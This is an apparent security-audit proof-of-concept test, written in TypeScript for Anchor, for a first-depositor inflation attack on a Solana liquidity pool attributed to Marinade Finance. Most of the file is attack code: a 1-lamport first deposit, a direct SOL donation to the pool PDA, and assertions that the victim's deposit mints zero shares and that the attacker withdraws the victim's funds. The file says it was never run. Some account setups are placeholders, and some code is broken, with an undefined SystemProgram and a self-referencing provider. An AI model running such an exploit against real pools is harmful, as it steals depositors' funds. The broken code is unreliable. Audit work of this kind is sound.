// =============================================================================
// MSA-01 PoC — Anchor integration test (TEST A–F)
//
// STATUS: *** NOT EXECUTED IN THIS ENVIRONMENT ***
// This test could NOT be run here: the sandbox has no Rust/Anchor/Solana
// toolchain (cargo/rustc/solana-test-validator/anchor all absent), crates.io and
// release-asset hosts are network-blocked, so marinade_finance.so for commit
// 5948b2f5 could not be built or deployed.  This file is the reproducible PoC
// for Phase 3, to be run in a normal dev environment:
//
//   anchor test --skip-local-validator   (against a LOCAL validator only)
//
// NEVER run this against Mainnet or public Testnet.
//
// Attack sequence (all on a fresh pool, all local):
//   TEST A: attacker = first LP, deposit A=1 lamport         -> record supplies
//   TEST B: attacker donates D = v SOL directly to liq_pool_sol_leg_pda
//   TEST C: victim deposits v SOL                            -> record LP minted
//   TEST D: attacker remove_liquidity(all)                   -> record proceeds
//   TEST E: sweep D vs liquidity_sol_cap rejection point
//   TEST F: existing pool with nonzero lp_supply + nonzero mSOL leg
// =============================================================================

import * as anchor from "@coral-xyz/anchor";
import { Program, BN, web3 } from "@coral-xyz/anchor";
import { assert } from "chai";

const SYSTEM_PROGRAM_ID = web3.SystemProgram.programId;

describe("MSA-01 LP first-depositor / inflation attack PoC", () => {
  const provider = anchor.env.ANCHOR_PROVIDER_URL!.startsWith("http://127.0.0.1") ||
                   provider_env_is_local()
    ? anchor.getProvider()
    : (() => { throw new Error("REFUSING TO RUN: provider is not a local validator"); })();

  function provider_env_is_local(): boolean {
    const url = process.env.ANCHOR_PROVIDER_URL || "";
    return url.includes("127.0.0.1") || url.includes("localhost");
  }

  // ---- PDA helpers (seeds from state/mod.rs + state/liq_pool.rs) ----
  const programId = new web3.PublicKey("MarBmsSgKXdrN1egZf5sqe1TMai9K1rChYNDJgjq7aD");
  // NOTE: for a locally built program use the declare_id! of your local build.

  const findState = (nonce: BN) =>
    web3.PublicKey.findProgramAddressSync([Buffer.from("state"), nonce.toArrayLike(Buffer, "le", 8)], programId);
  const findReserve = (state: web3.PublicKey) =>
    web3.PublicKey.findProgramAddressSync([Buffer.from("reserve"), state.toBuffer()], programId);
  const findLiqSol = (state: web3.PublicKey) =>
    web3.PublicKey.findProgramAddressSync([Buffer.from("liq_sol"), state.toBuffer()], programId);
  const findLiqMint = (state: web3.PublicKey) =>
    web3.PublicKey.findProgramAddressSync([Buffer.from("liq_mint"), state.toBuffer()], programId);
  const findLiqStSolAuthority = (state: web3.PublicKey) =>
    web3.PublicKey.findProgramAddressSync([Buffer.from("liq_st_sol_authority"), state.toBuffer()], programId);

  const LAMPORTS = (sol: number) => new BN(sol * 1e9);

  it("TEST A-D: fresh-pool first-depositor inflation attack", async () => {
    const program = (anchor.workspace as any).MarinadeFinance as Program;
    const attacker = (provider as anchor.AnchorProvider).wallet;
    const victim = web3.Keypair.generate();
    const airdrop = async (kp: web3.Keypair, sol: number) => {
      const sig = await provider.connection.requestAirdrop(kp.publicKey, LAMPORTS(sol).toNumber());
      await provider.connection.confirmTransaction(sig);
    };
    await airdrop(victim, 100);

    const nonce = new BN(123456);
    const [statePda] = findState(nonce);
    const [reservePda] = findReserve(statePda);
    const [liqSolPda] = findLiqSol(statePda);
    const [liqMintPda] = findLiqMint(statePda);
    const [liqStSolAuthority] = findLiqStSolAuthority(statePda);
    const liqMsolLeg = web3.Keypair.generate(); // mSOL ATA owned by liq_st_sol_authority

    // ---- initialize (admin) ----
    await program.methods
      .initialize({
        adminAuthority: attacker.publicKey, // args per InitializeData
        validatorList: web3.Keypair.generate().publicKey,
        stakeList: web3.Keypair.generate().publicKey,
        liqPool: {
          lpLiquidityTarget: LAMPORTS(50), lpMaxFee: { basisPoints: new BN(1000) },
          lpMinFee: { basisPoints: new BN(0) }, lpTreasuryCut: { basisPoints: new BN(0) },
        },
        delayedUnstakeFee: { basisPoints: new BN(0) }, // (field removed post-#110; adapt to commit)
        withdrawStakeAccountEnabled: false,
        minStake: LAMPORTS(0.01), // ...
      } as any)
      .accounts({ /* ...per instruction accounts... */ } as any)
      .rpc();

    // TEST A — attacker first deposit of 1 lamport
    const lpAtaAttacker = /* derive ATA(attacker, liqMintPda) */ web3.Keypair.generate().publicKey;
    await program.methods
      .addLiquidity(new BN(1))
      .accounts({ /* state, liqPool, liqPoolSolLegPda, liqPoolLpMint, transferFrom, mintLpTo, ... */ } as any)
      .rpc();
    let mintInfo = await provider.connection.getParsedAccountInfo(liqMintPda);
    const supplyAfterA = (mintInfo.value!.data as any).parsed.info.supply;
    console.log("TEST A: lp_mint.supply =", supplyAfterA, "(expect 1)");
    assert.equal(supplyAfterA, "1", "first deposit must mint 1:1");

    // TEST B — direct donation: system transfer to liq_pool_sol_leg_pda
    const before = await provider.connection.getBalance(liqSolPda);
    const D = 10 * 1e9;
    const tx = new web3.Transaction().add(
      SystemProgram.transfer({ fromPubkey: attacker.publicKey, toPubkey: liqSolPda, lamports: D })
    );
    await provider.sendAndConfirm(tx);
    const after = await provider.connection.getBalance(liqSolPda);
    console.log("TEST B: sol leg before/after donation:", before, after);
    assert.equal(after - before, D, "donation must be accepted by the System-owned PDA");

    // TEST C — victim deposits v = 10 SOL  -> expect 0 LP shares minted
    const v = 10 * 1e9;
    const lpAtaVictim = /* ATA(victim, liqMintPda) */ web3.Keypair.generate().publicKey;
    const victimSolBefore = await provider.connection.getBalance(victim.publicKey);
    await program.methods
      .addLiquidity(new BN(v))
      .accounts({ /* ..., transferFrom: victim, signer: victim, mintLpTo: lpAtaVictim */ } as any)
      .signers([victim])
      .rpc();
    const victimSolAfter = await provider.connection.getBalance(victim.publicKey);
    mintInfo = await provider.connection.getParsedAccountInfo(liqMintPda);
    const supplyAfterC = (mintInfo.value!.data as any).parsed.info.supply;
    const victimLp = await provider.connection.getParsedAccountInfo(lpAtaVictim)
      .then(a => (a.value?.data as any)?.parsed?.info?.tokenAmount?.amount ?? "0");
    console.log("TEST C: victim LP =", victimLp, "mint supply =", supplyAfterC,
                "victim SOL spent =", victimSolBefore - victimSolAfter);
    // THE ZERO-SHARE MINT — the core of MSA-01:
    assert.equal(victimLp, "0", "victim received ZERO LP shares (attack condition)");
    assert.equal(supplyAfterC, "1", "mint supply unchanged");

    // TEST D — attacker withdraws all (1 LP share)
    const attackerSolBefore = await provider.connection.getBalance(attacker.publicKey);
    await program.methods
      .removeLiquidity(new BN(1))
      .accounts({ /* ..., transferToLpFromSolLeg: attacker, transferToLpFromMsolLeg: attacker ATA ... */ } as any)
      .rpc();
    const attackerSolAfter = await provider.connection.getBalance(attacker.publicKey);
    const proceeds = attackerSolAfter - attackerSolBefore + 5000; // +2x fee approx
    console.log("TEST D: attacker proceeds ~", proceeds, "invested = 1 +", D,
                " PROFIT =", proceeds - (1 + D), " lamports");
    assert.isAbove(proceeds - (1 + D), v * 0.99, "attacker profit ~= victim deposit");

    const victimResidual = await provider.connection.getParsedAccountInfo(lpAtaVictim);
    console.log("TEST D: victim residual LP =", victimResidual);
  });

  it("TEST E: donation sweep vs liquidity_sol_cap", async () => {
    // Repeat TEST A-C with liquidity_sol_cap = C and donations D in a sweep:
    // expect victim add_liquidity to FAIL with LiquidityIsCapped once
    //   sol_leg(R + 1 + D) + v > C   (cap counts the rent floor R = 2_039_280)
    // and find the exact rejection point; assert D_min <= D_max non-empty.
  });

  it("TEST F: nonzero lp_supply and nonzero mSOL leg", async () => {
    // Setup: two LPs deposit 1_000_000 lamports each; transfer mSOL into liq_pool_msol_leg_pda.
    // Then attacker donates D >= v*S - T + 1 and victim deposits v -> 0 shares.
    // Expected: required donation is reduced by the pool value T; the attacker
    // withdraws the mSOL leg as well; profit = v (+ his own mSOL value).
  });
});
